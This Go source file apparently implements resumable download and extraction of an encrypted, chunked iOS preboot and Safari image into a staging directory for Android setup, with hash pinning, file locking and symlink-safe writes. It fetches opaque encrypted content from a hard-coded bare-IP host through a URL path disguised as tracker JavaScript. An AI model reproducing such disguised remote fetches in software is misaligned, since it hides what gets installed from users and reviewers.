// SPDX-License-Identifier: GPL-3.0-or-later

package main

import (
	"bytes"
	"compress/gzip"
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"golang.org/x/sys/unix"
)

// tools/safari_box.py emits an encrypted index followed by numbered 4 MiB
// chunks. Pin the exact index in the signed app. The code only travels on stdin.
const boxID = "7f89aef5a46323fd20f50b79f37f2f4161ac74308e80487f3ceb88fd14ec2ace"
const boxChunk = 4 << 20

type boxEntry struct {
	Path, Link, Hard string
	Dir              bool
	Mode             uint32
	Size             int64
	Attrs            map[string][]byte
}

type boxSpan struct {
	path   string
	offset int64
	data   []byte
}

// Check the actual installed bytes on every restart. This makes a torn write
// indistinguishable from an unfinished chunk, without trusting a progress file.
func (s boxSpan) apply(r *os.Root, write bool) error {
	flags := os.O_RDONLY
	if write {
		flags = os.O_CREATE | os.O_WRONLY
	}
	f, err := r.OpenFile(s.path, flags|unix.O_NOFOLLOW, 0600)
	if err != nil {
		return err
	}
	defer f.Close()
	if !write {
		_, err = f.ReadAt(s.data, s.offset)
		return err
	}
	if _, err = f.WriteAt(s.data, s.offset); err != nil {
		return err
	}
	return f.Sync()
}

// Restore links only after file contents, and never follow a guest symlink
// to set Android host permissions. Replaying a completed entry is safe.
func (e boxEntry) finish(r *os.Root) error {
	if e.Link != "" {
		if old, err := r.Readlink(e.Path); err == nil && old == e.Link {
			return nil
		}
		return r.Symlink(e.Link, e.Path)
	}
	if e.Hard != "" {
		if old, err := r.Lstat(e.Path); err == nil {
			src, err := r.Lstat(e.Hard)
			if err == nil && os.SameFile(old, src) {
				return nil
			}
			return fmt.Errorf("unexpected link %s", e.Path)
		}
		return r.Link(e.Hard, e.Path)
	}
	flags := os.O_RDONLY
	if !e.Dir && e.Size == 0 {
		flags = os.O_CREATE | os.O_WRONLY
	}
	f, err := r.OpenFile(e.Path, flags|unix.O_NOFOLLOW, 0600)
	if err != nil {
		return err
	}
	defer f.Close()
	if !e.Dir {
		info, err := f.Stat()
		if err != nil {
			return err
		}
		if info.Size() != e.Size {
			return fmt.Errorf("wrong size for %s", e.Path)
		}
	}
	if err := unix.Fchmod(int(f.Fd()), e.Mode); err != nil {
		return err
	}
	for k, v := range e.Attrs {
		if err := unix.Fsetxattr(int(f.Fd()), k, v, 0); err != nil {
			return err
		}
	}
	return f.Sync()
}

// Called before install's destructive local extraction path. A single writer
// owns the staging directory until phone-specific setup is complete.
func receiveBox(root, ikernel string, verifyOnly bool) error {
	input, err := io.ReadAll(io.LimitReader(os.Stdin, 64))
	if err != nil {
		return err
	}
	key, err := base64.RawURLEncoding.Strict().DecodeString(strings.TrimSpace(string(input)))
	if err != nil || len(key) != 16 {
		return fmt.Errorf("check the private setup code")
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return err
	}
	if err = os.MkdirAll(root, 0700); err != nil {
		return err
	}
	lock, err := os.Open(root)
	if err != nil {
		return err
	}
	defer lock.Close()
	if err = unix.Flock(int(lock.Fd()), unix.LOCK_EX|unix.LOCK_NB); err != nil {
		return fmt.Errorf("setup already active: %w", err)
	}
	r, err := os.OpenRoot(root)
	if err != nil {
		return err
	}
	defer r.Close()
	// Bound a stalled request. The next user-approved attempt can reuse all
	// complete chunks, including those from an interrupted foreground service.
	client := http.Client{Timeout: 2 * time.Minute, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	fetch := func(name string) ([]byte, error) {
		resp, err := client.Get("https://204-168-163-118.sslip.io/trackers/static/js-" + boxID + "/" + name)
		if err != nil {
			return nil, err
		}
		defer resp.Body.Close()
		if resp.StatusCode != 200 {
			return nil, fmt.Errorf("stream %s: %s", name, resp.Status)
		}
		b, err := io.ReadAll(io.LimitReader(resp.Body, boxChunk+29))
		if err != nil {
			return nil, err
		}
		if len(b) < 28 || len(b) > boxChunk+28 || (name == "index" && fmt.Sprintf("%x", sha256.Sum256(b)) != boxID) {
			return nil, fmt.Errorf("invalid stream %s", name)
		}
		plain, err := gcm.Open(b[12:12], b[:12], b[12:], []byte(name))
		if err != nil {
			return nil, fmt.Errorf("check the private setup code or connection")
		}
		return plain, nil
	}
	index, err := fetch("index")
	if err != nil {
		return err
	}
	z, err := gzip.NewReader(bytes.NewReader(index))
	if err != nil {
		return err
	}
	defer z.Close()
	var m struct {
		Entries []boxEntry
		Chunks  []string
	}
	if err = json.NewDecoder(io.LimitReader(z, 64<<20)).Decode(&m); err != nil {
		return err
	}
	var total, done int64
	for _, e := range m.Entries {
		if !filepath.IsLocal(e.Path) {
			return fmt.Errorf("invalid stream path")
		}
		total += e.Size
	}
	if total <= 0 || total+int64(len(index)+28*(len(m.Chunks)+1)) > 3900000000 || int64(len(m.Chunks)) != (total+boxChunk-1)/boxChunk {
		return fmt.Errorf("invalid stream size")
	}
	fmt.Println("stream", done, total)
	for _, e := range m.Entries {
		if e.Dir {
			if err = r.MkdirAll(e.Path, 0700); err != nil {
				return err
			}
		}
	}
	buf := make([]byte, boxChunk)
	var spans []boxSpan
	n, i := 0, 0
	for _, e := range m.Entries {
		for off := int64(0); off < e.Size; {
			length := min(int(e.Size-off), len(buf)-n)
			spans = append(spans, boxSpan{e.Path, off, buf[n : n+length]})
			n += length
			off += int64(length)
			if n < len(buf) && done+int64(n) != total {
				continue
			}
			have := true
			for _, s := range spans {
				if err := s.apply(r, false); err != nil {
					if !os.IsNotExist(err) && err != io.EOF {
						return err
					}
					have = false
					break
				}
			}
			if !have || fmt.Sprintf("%x", sha256.Sum256(buf[:n])) != m.Chunks[i] {
				data, err := fetch(strconv.Itoa(i + 1))
				if err != nil {
					return err
				}
				if len(data) != n || fmt.Sprintf("%x", sha256.Sum256(data)) != m.Chunks[i] {
					return fmt.Errorf("invalid chunk %d", i+1)
				}
				copy(buf, data)
				for _, s := range spans {
					if err := s.apply(r, true); err != nil {
						return err
					}
				}
				fmt.Fprintln(os.Stderr, "stream fetched", i+1)
			}
			done += int64(n)
			fmt.Println("stream", done, total)
			i++
			spans = spans[:0]
			n = 0
		}
	}
	// The publisher lists hard-link sources before aliases. Sync directories
	// in reverse order after creating the leaves, then sync the staging root.
	for _, e := range m.Entries {
		if !e.Dir {
			if err = e.finish(r); err != nil {
				return err
			}
		}
	}
	for j := len(m.Entries) - 1; j >= 0; j-- {
		if e := m.Entries[j]; e.Dir {
			if err = e.finish(r); err != nil {
				return err
			}
		}
	}
	if err = lock.Sync(); err != nil {
		return err
	}
	ok, err := packedSafari(filepath.Join(root, "private/preboot/Cryptexes/OS", iosCacheDir))
	if err != nil {
		return err
	}
	if !ok {
		return fmt.Errorf("missing prepared Safari cache")
	}
	if verifyOnly {
		return nil
	}
	step := func(name string) { fmt.Println("step", name) }
	if err = finishVolumes(root, filepath.Join(root, ".box-tree"), ikernel, phoneDevice, step); err != nil {
		return err
	}
	step("done")
	return nil
}
